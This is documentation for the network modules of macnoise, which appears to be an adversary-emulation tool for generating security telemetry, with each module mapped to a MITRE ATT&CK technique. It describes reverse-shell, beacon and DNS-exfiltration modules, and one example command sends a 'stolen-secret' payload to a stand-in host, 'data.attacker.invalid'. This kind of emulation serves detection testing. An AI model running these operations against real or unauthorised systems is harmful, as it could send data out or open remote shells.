# network

TCP, UDP, DNS, HTTP, listener, reverse-shell, and TLS operations.

## Modules

### `net_connect`
Initiates one cancellable TCP connection without adding application-layer traffic. Maps to T1095.

```bash
macnoise run net_connect --param target=10.0.0.1 --param port=443
```

### `net_http`
Sends exact GET or POST requests, including an optional body and repeated intervals. The stock beacon and exfiltration recipes compose this operation. Maps to T1071.001.

```bash
macnoise run net_http --param target=https://example.com --param method=GET
macnoise scenario configs/scenarios/network_only.yaml
```

### `net_listen`
Opens a local listener and simulates an inbound self-connection. Maps to T1571.

### `net_udp`
Sends one UDP datagram. By default it sends to a local socket and confirms receipt; with a target and port, it reports only that the operating system accepted the datagram. Maps to T1095.

```bash
macnoise run net_udp
macnoise run net_udp --param target=10.0.0.1 --param port=5353
```

### `net_dns`
DNS resolution of configurable domains. Maps to T1071.004.

### `net_revshell`
Connects a shell to a remote listener (connection refused is expected without one). Maps to T1059.004.

### `net_tls`
Performs direct TLS handshakes to configurable endpoints and reports the negotiated version, cipher suite, and server certificate subject. Use it when you need TLS telemetry without an HTTP request. Pass `insecure=true` to connect without verifying the server certificate. Maps to T1573.002.

```bash
macnoise run net_tls
macnoise run net_tls --param targets="10.0.0.1:8443" --param insecure=true
```

### `net_dns_exfil`
Encodes a payload into base32 DNS subdomain labels and resolves each query. The `.invalid` TLD (RFC 6761) means queries never leave the resolver unless the base domain is overridden. Maps to T1048.003.

```bash
macnoise run net_dns_exfil
macnoise run net_dns_exfil --param payload="stolen-secret" --param base_domain="data.attacker.invalid"
```
